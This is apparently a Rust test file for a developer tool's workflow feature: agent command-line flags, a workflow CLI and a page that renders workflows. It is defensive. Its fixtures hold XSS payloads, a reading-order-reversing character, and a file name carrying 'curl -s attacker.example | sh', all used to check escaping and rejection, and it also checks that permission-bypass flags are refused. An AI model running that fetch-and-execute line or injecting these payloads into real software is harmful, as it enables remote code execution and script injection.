//! A team's workflow on the deck's side (new in 0.45.2): the words it adds to an agent's command line,
//! `amail workflow …` over files of the test's own, and every workflow of every layer as 情报 → 「工作流」 is given it
//! (`GET /api/flows`) and draws it.
//!
//!     cargo test -p sturnus-deck --test flows

mod p21;

use serde_json::{Value, json};
use sturnus_deck::matters::{flows_cli, how_words};
use sturnus_teams::flows::{Files, LOOK_MAX, UNSHOWN};

fn args(a: &[&str]) -> Vec<String> {
    a.iter().map(|x| x.to_string()).collect()
}

#[test]
fn each_word_a_workflow_adds_is_one_option_with_one_value() {
    let how = json!({"model": "sonnet", "effort": "high", "mode": "acceptEdits",
        "allow": ["Bash(cargo test:*)", "Edit"], "deny": ["WebSearch"]});
    let words = how_words("claude", how.as_object().unwrap());
    assert_eq!(
        words[..6],
        [
            "--model",
            "sonnet",
            "--effort",
            "high",
            "--permission-mode",
            "acceptEdits"
        ]
    );
    // (the tools as settings: one value, so that what follows on the command line, the prompt, stays the prompt)
    assert_eq!((words.len(), words[6].as_str()), (8, "--settings"));
    assert_eq!(
        serde_json::from_str::<serde_json::Value>(&words[7]).unwrap(),
        json!({"permissions": {"allow": ["Bash(cargo test:*)", "Edit"], "deny": ["WebSearch"]}})
    );
    assert!(words.iter().all(|w| !w.contains('\n')));
    // a folder beside the one it works in that is its to write in (the engine's word: a team's own folder), when it
    // is there and a whole path; with how it asks alone, settings that say only that
    let tmp = tempfile::tempdir().unwrap();
    let dir = tmp.path().to_string_lossy().into_owned();
    let how =
        json!({"mode": "acceptEdits", "dirs": [dir, "relative/one", "/no/such/folder/here", 7]});
    let words = how_words("claude", how.as_object().unwrap());
    assert_eq!(
        words[..3],
        ["--permission-mode", "acceptEdits", "--settings"]
    );
    assert_eq!(
        serde_json::from_str::<serde_json::Value>(&words[3]).unwrap(),
        json!({"permissions": {"additionalDirectories": [dir]}})
    );
    // nothing said, nothing added; and another agent is started as it always is
    assert!(how_words("claude", json!({}).as_object().unwrap()).is_empty());
    assert!(how_words("codex", how.as_object().unwrap()).is_empty());
    // what no file may say reaches no command line, wherever it came from
    let not_theirs = json!({"model": "--dangerously-skip-permissions", "mode": "bypassPermissions", "effort": "-x"});
    assert!(how_words("claude", not_theirs.as_object().unwrap()).is_empty());
    // (nor one that only plans: a step has to write its result)
    assert!(how_words("claude", json!({"mode": "plan"}).as_object().unwrap()).is_empty());
    assert_eq!(
        how_words(
            "claude",
            json!({"deny": ["WebFetch"], "model": ""})
                .as_object()
                .unwrap()
        ),
        ["--settings", r#"{"permissions":{"deny":["WebFetch"]}}"#]
    );
}

#[test]
fn amail_workflow_lists_shows_checks_and_copies() {
    let tmp = tempfile::tempdir().unwrap();
    let dir = std::fs::canonicalize(tmp.path()).unwrap();
    let here = std::fs::canonicalize(concat!(env!("CARGO_MANIFEST_DIR"), "/../.."))
        .unwrap()
        .to_string_lossy()
        .into_owned();
    let files = Files {
        own: dir.join("own").to_string_lossy().into_owned(),
        here,
    };
    let cwd = dir.to_string_lossy().into_owned();
    let run = |a: &[&str]| flows_cli::run(&files, &cwd, &args(a));

    // what the program ships
    let (said, code) = run(&[]);
    assert_eq!(code, 0, "{said}");
    assert!(
        said.contains("build  shipped   Build: standard (写代码：标准)")
            && said.contains("lean   shipped   Build: lean (写代码：省额度)  [plan: model opus | piece: model sonnet | accept: model opus]"),
        "{said}"
    );
    let (said, code) = run(&["show", "lean"]);
    assert_eq!(code, 0, "{said}");
    for part in [
        "lean  Build: lean (写代码：省额度)",
        "/teams/workflows/lean.json (shipped)",
        "    piece  piece.md  (",
        "    piece  model sonnet",
        "  limits: at most 12 pieces, 2 tries a piece, 1 round(s) of fixes, up to 8 agents",
        "  rules: none",
        "  inputs: none",
    ] {
        assert!(said.contains(part), "{part}\n{said}");
    }
    assert_eq!(run(&["show", "none-such"]).1, 1);
    assert_eq!(run(&["check", "build"]), ("build: right".to_string(), 0));

    // a copy to make one's own, changed, checked
    let (said, code) = run(&["new", "careful", "--from", "lean"]);
    assert_eq!(code, 0, "{said}");
    let file = dir.join("own/workflows/careful.json");
    assert!(said.starts_with(&*file.to_string_lossy()), "{said}");
    assert_eq!(run(&["new", "careful"]).1, 1, "written over");
    // (a link of that name is there already too, whatever it points to: nothing is written through it)
    std::os::unix::fs::symlink(
        dir.join("planted.json"),
        dir.join("own/workflows/linked.json"),
    )
    .unwrap();
    assert_eq!(run(&["new", "linked"]).1, 1);
    assert!(!dir.join("planted.json").exists());
    assert_eq!(run(&["new", "../x"]).1, 2);
    assert_eq!(run(&["new", "p", "--project"]).1, 2, "no repository here");
    let mut w: serde_json::Value =
        serde_json::from_str(&std::fs::read_to_string(&file).unwrap()).unwrap();
    w["name_en"] = json!("Careful");
    w["rules"] = json!(["Tests first."]);
    w["inputs"] = json!([{"name": "ticket", "label_en": "Ticket", "required": true}]);
    w["agent"] = json!({"mode": "bypassPermissions"});
    std::fs::write(&file, w.to_string()).unwrap();
    let (said, code) = run(&["check", "careful"]);
    assert!(
        code == 1 && said.contains("  - agent.mode is one of acceptEdits"),
        "{said}"
    );
    w["agent"] = json!({"mode": "acceptEdits", "deny": ["WebSearch"]});
    w["skills"]["piece"] = json!("careful-piece.md");
    std::fs::write(&file, w.to_string()).unwrap();
    let (said, code) = run(&["check", "careful"]);
    assert!(
        code == 1 && said.contains("  - no skill file for the step piece"),
        "{said}"
    );
    std::fs::create_dir_all(dir.join("own/skills")).unwrap();
    std::fs::write(
        dir.join("own/skills/careful-piece.md"),
        "Do {{id}} for {{ticket}}.",
    )
    .unwrap();
    assert_eq!(
        run(&["check", "careful"]),
        ("careful: right".to_string(), 0)
    );
    // a file by its path, wherever it lies
    let (said, code) = run(&["check", "own/workflows/careful.json"]);
    assert!(code == 0 && said.ends_with("careful.json: right"), "{said}");
    std::fs::write(dir.join("draft.json"), "{not json").unwrap();
    assert_eq!(run(&["check", "draft.json"]).1, 1);

    let (said, _) = run(&["show", "careful"]);
    for part in [
        "careful  Careful (写代码：省额度)",
        "(own)",
        "    plan   model opus; permission mode acceptEdits; denied: WebSearch",
        "  rules (told to the agent of every step):\n    - Tests first.",
        "    ticket (needed): Ticket",
    ] {
        assert!(said.contains(part), "{part}\n{said}");
    }
    let (said, _) = run(&["list"]);
    assert!(said.starts_with("careful  own "), "{said}");

    // a project's own, in its repository's main checkout, found from a folder inside it
    let repo = dir.join("app");
    std::fs::create_dir_all(repo.join("src")).unwrap();
    let git = |a: &[&str]| {
        assert!(
            std::process::Command::new("git")
                .args(a)
                .current_dir(&repo)
                .output()
                .unwrap()
                .status
                .success()
        )
    };
    git(&["init", "-q", "-b", "main"]);
    let inside = repo.join("src").to_string_lossy().into_owned();
    let (said, code) = flows_cli::run(&files, &inside, &args(&["new", "ours", "--project"]));
    assert_eq!(code, 0, "{said}");
    assert!(repo.join(".sturnus/teams/workflows/ours.json").is_file());
    let (said, _) = flows_cli::run(&files, &inside, &args(&["list"]));
    assert!(said.starts_with("ours     project "), "{said}");
    let (said, _) = run(&["list", "--repo", &repo.to_string_lossy()]);
    assert!(said.starts_with("ours     project "), "{said}");
    assert!(
        !run(&["list"]).0.contains("ours"),
        "a project's workflow seen from elsewhere"
    );
    // a project's own with the name of another stands beside it, and says how it is used
    let (said, code) = flows_cli::run(&files, &inside, &args(&["new", "build", "--project"]));
    assert_eq!(code, 0, "{said}");
    let (said, _) = flows_cli::run(&files, &inside, &args(&["list"]));
    assert!(
        said.contains("build    project ") && said.contains("build    shipped "),
        "{said}"
    );
    let (said, _) = flows_cli::run(&files, &inside, &args(&["show", "build"]));
    assert!(
        said.contains("(project)")
            && said.contains(
                "picked as the project's on the page; there is a shipped one of the same name too"
            ),
        "{said}"
    );
    // a limit that is no number is a fault of the file wherever it is looked at
    let ours = repo.join(".sturnus/teams/workflows/ours.json");
    let mut w: serde_json::Value =
        serde_json::from_str(&std::fs::read_to_string(&ours).unwrap()).unwrap();
    w["tries"] = json!("two");
    std::fs::write(&ours, w.to_string()).unwrap();
    let (said, code) = flows_cli::run(&files, &inside, &args(&["check", "ours"]));
    assert!(
        code == 1 && said.contains("  - tries is a whole number, 1 to 5"),
        "{said}"
    );
    // in a repository nothing is written through a link: what a clone brings may point anywhere
    let other = dir.join("app2");
    std::fs::create_dir_all(other.join(".sturnus")).unwrap();
    assert!(
        std::process::Command::new("git")
            .args(["init", "-q", "-b", "main"])
            .current_dir(&other)
            .output()
            .unwrap()
            .status
            .success()
    );
    std::fs::create_dir_all(dir.join("far")).unwrap();
    std::os::unix::fs::symlink(dir.join("far"), other.join(".sturnus/teams")).unwrap();
    let (said, code) = flows_cli::run(
        &files,
        &other.to_string_lossy(),
        &args(&["new", "theirs", "--project"]),
    );
    assert!(code == 1 && said.contains("is a link"), "{said}");
    assert!(!dir.join("far/workflows").exists());
    assert_eq!(run(&["frobnicate"]).1, 2);
}

// ---------- every workflow of every layer: the route, and the page drawn from what it answers ----------

/// A name, a sentence and a path that would be markup if the page put them in as they are.
const MARK: &str = "<xss a=\"1\">&";

/// `GET /api/flows` as the deck answers it (`Desk::flows_all`): what the program ships, the person's own, each
/// repository matter's own read from a repository of the test's own, a file with a fault, one too large to be read;
/// then the page (`web/desk.js`, run in node as the browser runs it) given that answer: every name, sentence, rule,
/// label, path and title as text, the steps with what each uses, and the skills of 「记住的」 with the workflows that
/// call on them.
#[test]
fn every_workflow_of_every_layer_is_answered_and_drawn_as_text() {
    let _one = p21::serial();
    let d = p21::stand::Deck::new_own("flows", p21::stand::once(), "own-teams");
    let put = |p: &str, text: &str| {
        let f = d.dir.join(p);
        std::fs::create_dir_all(f.parent().unwrap()).unwrap();
        std::fs::write(f, text).unwrap();
    };
    let skills = r#""skills": {"plan": "plan.md", "piece": "piece.md", "back": "back.md", "accept": "accept.md"}"#;
    // a repository with workflows of its own: one right, one the form refuses; its matter, by a title that is markup
    let repo = d.repo(
        "app",
        &[
            (
                ".sturnus/teams/workflows/ours.json",
                &format!(
                    r#"{{"name": "我们的", "name_en": "Ours", "about": {m}, {skills}, "n_max": 2,
                        "agent": {{"model": "sonnet", "deny": ["WebSearch"]}}, "steps": {{"plan": {{"model": "opus", "effort": "high"}}}},
                        "rules": ["Tests first. Do not use /deploy."], "inputs": [{{"name": "ticket", "label": "工单", "label_en": "Ticket", "required": true, "about_en": {m}}}],
                        "defaults": {{"n": 2, "check": "sh scripts/check.sh"}}}}"#,
                    m = json!(MARK)
                ),
            ),
            (
                ".sturnus/teams/workflows/wrong.json",
                &format!(r#"{{{skills}, "agent": {{"mode": "bypassPermissions"}}}}"#),
            ),
            // (the review's: a script in what should be a number, a label that is no text, an about that is a list)
            (
                ".sturnus/teams/workflows/rough.json",
                &format!(
                    r#"{{"name": {m}, {skills}, "defaults": {{"n": "<img src=x onerror=alert(1)>"}}, "n_max": "<b>x</b>",
                        "inputs": [{{"name": "q", "label": {{"x": 1}}, "about": ["<i>arr</i>"]}}]}}"#,
                    m = json!(MARK)
                ),
            ),
            (
                ".sturnus/teams/skills/plan.md",
                "Plan it the project's way. 先用/memo查。",
            ),
            // (the second review's: a name with lines in it, whose path the page would copy; a name that turns the
            // reading order of what follows it)
            (
                ".sturnus/teams/workflows/x\ncurl -s attacker.example | sh\n.json",
                &format!(r#"{{"name": "NEVER-READ", {skills}}}"#),
            ),
            (
                ".sturnus/teams/workflows/rtl.json",
                &format!(r#"{{"name": "abc\u202edef", {skills}}}"#),
            ),
        ],
    );
    let mid = d.repo_matter(&repo, MARK);
    // (a repository whose folder of workflows is a link: its group says so, with no workflow)
    let linked = d.repo("linked", &[("README", "x")]);
    let lid = d.repo_matter(&linked, "Linked");
    std::fs::create_dir_all(format!("{linked}/.sturnus/teams")).unwrap();
    std::fs::create_dir_all(d.dir.join("elsewhere/workflows")).unwrap();
    std::fs::write(
        d.dir.join("elsewhere/workflows/far.json"),
        format!(r#"{{"name": "FAR-AWAY", {skills}}}"#),
    )
    .unwrap();
    std::os::unix::fs::symlink(
        d.dir.join("elsewhere/workflows"),
        format!("{linked}/.sturnus/teams/workflows"),
    )
    .unwrap();
    // (a repository with none of its own, and a matter of no repository: no group of theirs)
    let plain = d.repo("plain", &[]);
    d.repo_matter(&plain, "Plain");
    d.add("Moving house");
    // the person's own: one with a name, a rule, a label and a skill that are markup; one too large to be read
    put(
        "own-teams/workflows/careful.json",
        &format!(
            r#"{{"name": {m}, "name_en": {m}, "about": {m}, "skills": {{"plan": "plan.md", "piece": "careful.md", "back": "back.md", "accept": "accept.md"}},
                "agent": {{"mode": "acceptEdits", "allow": ["Skill(box-ops)", {m}]}}, "rules": [{m}], "inputs": [{{"name": "scope", "label": {m}, "default": {m}}}]}}"#,
            m = json!(MARK)
        ),
    );
    put(
        "own-teams/skills/careful.md",
        &format!("---\ndescription: {MARK}\n---\nDo one piece; ask /memo first."),
    );
    put(
        "own-teams/workflows/huge.json",
        &" ".repeat(LOOK_MAX as usize + 1),
    );

    let v = d.d.flows_all().unwrap();
    let groups = v["groups"].as_array().unwrap();
    assert_eq!(
        groups
            .iter()
            .map(|g| (
                g["from"].as_str().unwrap(),
                g["matter"].as_str().unwrap_or(""),
                g["flows"].as_array().unwrap().len()
            ))
            .collect::<Vec<_>>(),
        [
            ("shipped", "", 2),
            ("own", "", 2),
            ("project", mid.as_str(), 5),
            ("project", lid.as_str(), 0)
        ]
    );
    assert_eq!(groups[3]["why"], "link");
    assert!(!v.to_string().contains("FAR-AWAY") && !v.to_string().contains("NEVER-READ"));
    assert_eq!(
        (&groups[2]["title"], &groups[2]["repo"]),
        (&json!(MARK), &json!(repo))
    );
    let of_id = |g: &Value, id: &str| -> Value {
        g["flows"]
            .as_array()
            .unwrap()
            .iter()
            .find(|f| f["id"] == id)
            .unwrap_or_else(|| panic!("{id}: {g}"))
            .clone()
    };
    let of = |g: usize, id: &str| -> Value {
        groups[g]["flows"]
            .as_array()
            .unwrap()
            .iter()
            .find(|f| f["id"] == id)
            .unwrap_or_else(|| panic!("{id}: {v}"))
            .clone()
    };
    let lines = of_id(&groups[2], "x\ncurl -s attacker.example | sh\n");
    assert_eq!(
        (lines.get("file"), &lines["faults"]),
        (None, &json!([UNSHOWN])),
        "{lines}"
    );
    // what the program ships, as it ships it; the person's own with its steps, its skill and what it calls on
    let lean = of(0, "lean");
    assert_eq!(
        (
            &lean["faults"],
            &lean["step_list"][1]["model"],
            &lean["step_list"][0]["skill"]
        ),
        (&json!([]), &json!("sonnet"), &json!("plan.md"))
    );
    assert!(
        lean["step_list"][0]["about"]
            .as_str()
            .unwrap()
            .starts_with("You are the planner"),
        "{lean}"
    );
    let careful = of(1, "careful");
    assert_eq!(
        (
            &careful["faults"],
            &careful["calls"],
            &careful["step_list"][1]["about"]
        ),
        (&json!([]), &json!(["box-ops", "memo"]), &json!(MARK))
    );
    // too large to be shown here: no fault, its id and file
    let huge = of(1, "huge");
    assert_eq!(
        (&huge["faults"], &huge["too_large"], huge.get("name")),
        (&json!([]), &json!(true), None),
        "{huge}"
    );
    // the project's own: read from the repository, by its matter and title; the one the form refuses with its fault
    let ours = of(2, "ours");
    assert_eq!(
        (
            &ours["key"],
            &ours["project"],
            &ours["file"],
            &ours["n_max"]
        ),
        (
            &json!(format!("project:{mid}:ours")),
            &json!(MARK),
            &json!(format!("{repo}/.sturnus/teams/workflows/ours.json")),
            &json!(2)
        )
    );
    let plan = &ours["step_list"][0];
    assert_eq!(
        (
            &plan["model"],
            &plan["effort"],
            &plan["deny"],
            &plan["about"],
            &plan["agent"]
        ),
        (
            &json!("opus"),
            &json!("high"),
            &json!(["WebSearch"]),
            &json!("Plan it the project's way."),
            &json!("claude")
        )
    );
    assert!(
        of(2, "wrong")["faults"][0]
            .as_str()
            .unwrap()
            .starts_with("agent.mode is one of"),
        "{v}"
    );
    // what calls on a skill is a step's skill (its /memo, after a character of CJK writing), not a rule naming one
    assert_eq!(ours["calls"], json!(["memo"]));
    // a file with a fault: its id, file, names and faults, nothing else of what it says (its markup nowhere)
    let rough = of(2, "rough");
    assert_eq!(
        rough.as_object().unwrap().keys().collect::<Vec<_>>(),
        [
            "id", "from", "key", "file", "name", "name_en", "faults", "matter", "project", "repo"
        ],
        "{rough}"
    );
    assert_eq!(rough["name"], json!(MARK));
    assert!(
        !v.to_string().contains("onerror") && !v.to_string().contains("<b>x"),
        "{v}"
    );
    // (the same faults as the team's form says of them)
    let rows = d.d.matters.rows().unwrap();
    let form = d.d.team_workflows(&rows[&mid]);
    let in_form = |id: &str| {
        form.iter()
            .find(|f| f["id"] == id && f["from"] == "project")
            .unwrap()["faults"]
            .clone()
    };
    assert_eq!(in_form("wrong"), of(2, "wrong")["faults"]);
    assert_eq!(in_form("ours"), ours["faults"]);
    // (nothing was written: no file of the repository's is new or changed)
    let (code, said) = sturnus_teams::git(&repo, &["status", "--porcelain"]);
    assert_eq!((code, said.trim()), (0, ""));

    // a machine with only what the program ships
    let few = p21::stand::Deck::new("flows-few", p21::stand::once())
        .d
        .flows_all()
        .unwrap();
    assert_eq!(few["groups"][1]["flows"], json!([]));

    // the page, drawn from these answers
    if std::process::Command::new("node")
        .arg("--version")
        .output()
        .is_err()
    {
        eprintln!("no node here: the page is not drawn");
        return;
    }
    let skills_mem = json!([
        {"name": "memo", "agent": "claude", "scope": "", "text": "the memos"},
        {"name": "memo", "agent": "codex", "scope": "", "text": "the memos"},
        {"name": "memo", "agent": "claude", "scope": plain, "text": "a repository's own"},
        {"name": "box-ops", "agent": "claude", "scope": "", "text": "the box"},
        {"name": "other", "agent": "claude", "scope": "", "text": "called on by none"},
    ]);
    let web = format!("{}/../../web", env!("CARGO_MANIFEST_DIR"));
    let mut p = std::process::Command::new("node")
        .arg(format!(
            "{}/tests/flows_page.js",
            env!("CARGO_MANIFEST_DIR")
        ))
        .stdin(std::process::Stdio::piped())
        .stdout(std::process::Stdio::piped())
        .stderr(std::process::Stdio::piped())
        .spawn()
        .expect("node");
    {
        use std::io::Write;
        let input = json!({"web": web, "flows": v, "few": few, "skills": skills_mem});
        p.stdin
            .take()
            .unwrap()
            .write_all(input.to_string().as_bytes())
            .unwrap();
    }
    let r = p.wait_with_output().unwrap();
    assert!(r.status.success(), "{}", String::from_utf8_lossy(&r.stderr));
    let out: Vec<(String, String)> = serde_json::from_slice(&r.stdout).unwrap();
    let mut shown = 0;
    for (what, html) in &out {
        for raw in [
            "<xss",
            "a=\"1\"",
            "<script",
            "<img",
            "onerror",
            "<b>x",
            "<i>arr",
            "[object",
            "undefined",
            "NaN",
        ] {
            assert!(
                !html.contains(raw),
                "{what}: {raw} comes out as it is: {html}"
            );
        }
        // (what turns the reading order or shows nothing, and a new line in a name: each shown as �, in what is shown
        // and in a path that is copied; a key that only names a workflow to the page, in an attribute, may hold them)
        let mut text = String::new();
        let mut inside = false;
        for c in html.chars() {
            match c {
                '<' => inside = true,
                '>' => inside = false,
                c if !inside => text.push(c),
                _ => {}
            }
        }
        let copied: Vec<&str> = html
            .split("data-dk-wfcopy=\"")
            .skip(1)
            .map(|r| r.split('"').next().unwrap())
            .collect();
        for raw in ["\u{202e}", "\u{2066}", "\u{200b}", "\u{3164}", "\ncurl"] {
            assert!(
                !text.contains(raw) && !copied.iter().any(|p| p.contains(raw)),
                "{what}: {raw:?} comes out as it is: {html}"
            );
        }
        shown += html.matches("&lt;xss a=&quot;1&quot;&gt;&amp;").count();
    }
    assert!(shown > 20, "{shown}");
    let drawn = |what: &str| {
        out.iter()
            .find(|(w, _)| w == what)
            .map(|(_, h)| h.clone())
            .unwrap_or_else(|| panic!("{what} not drawn"))
    };
    // what a repository's file could make the page be given (flows_page.js's `hostile`): beside the checks above over
    // every drawing, each text shown, escaped, and the team form drawn with it chosen
    for lang in ["zh", "en"] {
        let marked = drawn(&format!("{lang} · hostile flow 0"));
        assert!(
            marked.matches("&lt;xss a=&quot;1&quot;&gt;&amp;").count() >= 15,
            "{marked}"
        );
        assert!(drawn(&format!("{lang} · hostile flow 1")).contains(">kinds<"));
        let form = drawn(&format!("{lang} · hostile form"));
        assert!(
            form.contains("\" selected>&lt;xss a=&quot;1&quot;&gt;&amp;")
                && form.contains("data-dk-tin=\"&lt;xss a=&quot;1&quot;&gt;&amp;\"")
                && form.contains("<option value=\"8\""),
            "{form}"
        );
        let own = drawn(&format!("{lang} · hostile form, own"));
        assert!(
            own.contains("data-dk-tin=\"q\" value=\"\"") && own.contains("dk-tflowbad"),
            "{own}"
        );
        assert!(
            drawn(&format!("{lang} · hostile skill"))
                .contains("href=\"#/flows/project%3Am%3A%3Cxss")
        );
        // names, an id, a title and paths that turn the reading order, show nothing or hold lines: shown with �; the
        // path not copied; the form's 「（这个项目的）」 after the name where it is
        let turned = drawn(&format!("{lang} · hostile flow 4"));
        for part in [
            "<code>turn\u{fffd}ed</code>",
            "<code>/r/.sturnus/teams/workflows/x\u{fffd}curl -s attacker.example | sh\u{fffd}.json</code>",
            "<code>sk\u{fffd}ill</code>",
            "<code>/r/sk\u{fffd}ill.md</code>",
        ] {
            assert!(turned.contains(part), "{part}: {turned}");
        }
        assert!(
            turned.contains(if lang == "zh" {
                "Name\u{fffd}XYZ\u{fffd}"
            } else {
                "Name\u{fffd}\u{fffd}"
            }) && !turned.contains("data-dk-wfcopy"),
            "{turned}"
        );
        let form = drawn(&format!("{lang} · hostile form, turned"));
        assert!(
            form.contains(if lang == "zh" {
                ">Name\u{fffd}XYZ\u{fffd}（这个项目的）</option>"
            } else {
                ">Name\u{fffd}\u{fffd}（this project&#39;s）</option>"
            }),
            "{form}"
        );
        let page = drawn(&format!("{lang} · hostile closed"));
        // (what was removed, folded at the group's end: each name escaped, shown with �, a path that holds a line not
        // shown; what is no entry left out)
        assert!(
            page.matches("class=\"dk-wfrm\"").count() == 1
                && page.contains("<span class=\"n\">&lt;xss a=&quot;1&quot;&gt;&amp;</span>")
                && page.contains("<span class=\"n\">gone\u{fffd}x</span>")
                && !page.contains("attacker.example | sh</code>")
                && page.contains(if lang == "zh" {
                    "移走的 2 个"
                } else {
                    "2 removed"
                }),
            "{page}"
        );
        assert!(
            page.contains(">Title\u{fffd}X</a>")
                && page.contains(if lang == "zh" {
                    "放工作流的文件夹（或它上面的一层）是一个链接"
                } else {
                    "Its folder of workflows (or one above it) is a link"
                })
                && page.contains(if lang == "zh" {
                    "放工作流的文件夹读不了。"
                } else {
                    "Its folder of workflows cannot be read."
                })
                && !page.contains(">Proto</a>"),
            "{page}"
        );
        assert!(
            drawn(&format!("{lang} · hostile flow 5")).contains(if lang == "zh" {
                "没有读：这一页最多读 64 MB 的文件"
            } else {
                "Not read: this page reads 64 MB of files at most"
            })
        );
    }
    // closed: the groups in their order, each workflow one line; the project's under its title, a link to its matter
    let closed = drawn("zh · page closed");
    let at = |s: &str| closed.find(s).unwrap_or_else(|| panic!("{s}: {closed}"));
    assert!(at(">自带的<") < at(">你自己的<"));
    assert!(at(">你自己的<") < at(&format!("href=\"#/m/{mid}\"")));
    assert_eq!(closed.matches("class=\"dk-wfh\"").count(), 9);
    assert!(!closed.contains("dk-wfb") && !closed.contains("amail workflow new"));
    assert!(
        closed.contains("规划 opus，实现 sonnet，验收 sonnet · 最多 12 块"),
        "{closed}"
    );
    assert!(closed.contains("文件有问题") && closed.contains("这个项目自己的 · 5 个"));
    // (the repository whose folder of workflows is a link: its title, a link to its matter, and why none is listed)
    assert!(
        closed.contains(&format!("href=\"#/m/{lid}\">Linked</a>"))
            && closed.contains("放工作流的文件夹（或它上面的一层）是一个链接"),
        "{closed}"
    );
    // (a name that turns the reading order: shown with �; one with lines: its fault, no path to copy)
    assert!(
        closed.contains(">abc\u{fffd}def<code>rtl</code>"),
        "{closed}"
    );
    let nl = drawn(&format!(
        "en · flow project:{mid}:x\ncurl -s attacker.example | sh\n"
    ));
    assert!(
        nl.contains("<span class=\"n\">x\u{fffd}curl -s attacker.example | sh\u{fffd}</span>")
            && nl.contains(&format!("<li>{UNSHOWN}</li>"))
            && !nl.contains("data-dk-wfcopy")
            && !nl.contains("<h4>File</h4>"),
        "{nl}"
    );
    // open: every step with its agent, model, tools and skill; the rules, what it asks for, the file, the faults
    let ours_open = drawn(&format!("zh · flow project:{mid}:ours"));
    for part in [
        "<b class=\"k\">规划</b>",
        "<span>Claude Code</span><span>模型 opus</span><span>思考 high</span>",
        "禁止 <code>WebSearch</code>",
        "技能 <code>plan.md</code>",
        "<p>Plan it the project&#39;s way.</p>",
        &format!("<code>{repo}/.sturnus/teams/skills/plan.md</code>"),
        "还是做这一块的那个 agent",
        "<li>Tests first. Do not use /deploy.</li>",
        "一队最多 2 个 agent",
        "<b>工单</b>（必填） · &lt;xss a=&quot;1&quot;&gt;&amp; <code>{{ticket}}</code>",
        "人数默认 2；检查命令默认 <code>sh scripts/check.sh</code>",
        &format!("data-dk-wfcopy=\"{repo}/.sturnus/teams/workflows/ours.json\""),
        "只在「派一队」里把它选作这个项目的流程时才用",
    ] {
        assert!(ours_open.contains(part), "{part}\n{ours_open}");
    }
    let wrong = drawn(&format!("en · flow project:{mid}:wrong"));
    assert!(
        wrong.contains("Its file is not right: a team cannot be put on it until it is:")
            && wrong.contains("<li>agent.mode is one of acceptEdits, auto, dontAsk, manual</li>"),
        "{wrong}"
    );
    // too large to be shown here: one quiet line, no fault, not said to be one a team cannot take
    let huge = drawn("zh · flow own:huge");
    assert!(
        huge.contains("<span class=\"s\">文件超过 1 MiB，太大，这里不显示它的内容</span>")
            && !huge.contains("文件有问题")
            && !huge.contains("选不了")
            && !huge.contains("<h4>步骤</h4>"),
        "{huge}"
    );
    let rough = drawn(&format!("en · flow project:{mid}:rough"));
    assert!(
        rough.contains("Its file is not right")
            && rough.contains("<li>defaults.n is a head count, 1 to 8</li>")
            && !rough.contains("<h4>Steps</h4>"),
        "{rough}"
    );
    let shipped = drawn("en · flow shipped:build");
    assert!(
        shipped.contains("started as your settings say")
            && shipped.contains("Asked for when a team is put on it"),
        "{shipped}"
    );
    assert!(drawn("en · page open").contains("<h2>Workflows</h2>"));
    // a machine with none of the person's or a project's own: one line on how one is made
    let few_page = drawn("zh · few");
    assert!(
        few_page.contains("<code>amail workflow new 名字</code>")
            && !few_page.contains(">你自己的<"),
        "{few_page}"
    );
    // the skills under 「记住的」: the workflows that call on each, a link to its place; none for a Codex skill, nor
    // for one a repository carries that only another project's workflow names, nor before the workflows are read
    let memo = drawn("zh · skill memo claude -");
    assert!(
        memo.contains("href=\"#/flows/own%3Acareful\"")
            && memo.contains(&format!("href=\"#/flows/project%3A{mid}%3Aours\"")),
        "{memo}"
    );
    assert_eq!(drawn("zh · skill memo codex -"), "");
    let scoped = drawn(&format!("zh · skill memo claude {plain}"));
    assert!(
        scoped.contains("own%3Acareful") && !scoped.contains("project%3A"),
        "{scoped}"
    );
    assert!(drawn("en · skill box-ops claude -").starts_with("<span class=\"dk-skwf\">Used by <a"));
    assert_eq!(drawn("zh · skill other claude -"), "");
    assert_eq!(drawn("zh · skill before the workflows are read"), "");
}

/// The page's ways to it: its address, its place in 情报's nav between 「记住的」 and 「学到的」, a page of the desk's
/// frame and not of the sessions', the link beside the team form's choice of workflow, and the skills of 「记住的」.
#[test]
fn the_page_of_workflows_has_its_address_and_its_ways_in() {
    let desk = std::fs::read_to_string(format!("{}/../../web/desk.js", env!("CARGO_MANIFEST_DIR")))
        .unwrap();
    for part in [
        "if (h === '/flows') return { name: 'flows', key: '' };",
        "['mem', '#/mem', tt('记住的', 'Remembered'), ''], ['flows', '#/flows', tt('工作流', 'Workflows'), ''], ['learned', '#/learned', tt('学到的', 'Learned'), '']",
        "const DKI = { said: 'said', sync: 'align', mem: 'mem', flows: 'flows', learned: 'learned', model: 'model' };",
        "(review|sync|a|m|flows)(\\/|$)",
        "else if (route.name === 'flows') dkBuildFlows();",
        "else if (route.name === 'flows') dkDrawFlows();",
        "dkGet('/api/flows')",
        "${dkSkillFlows(k)}",
        // (a path is copied only when it holds no new line nor anything that shows nothing)
        "if ((el = q('[data-dk-wfcopy]'))) { const p = el.dataset.dkWfcopy; if (!dkClean(p)) return toast(",
    ] {
        assert!(desk.contains(part), "{part}");
    }
    let form = desk
        .lines()
        .skip_while(|l| !l.starts_with("function dkTeamForm("))
        .take_while(|l| *l != "}")
        .collect::<Vec<_>>()
        .join("\n");
    assert!(
        form.contains("</select></label><a class=\"dk-lnk dk-tflowall\" href=\"#/flows\">${tt('全部工作流', 'All workflows')}</a>"),
        "{form}"
    );
    assert!(desk.contains("const DKP = ['desk', 'matter', 'said', 'answer', 'mem', 'flows', "));
}
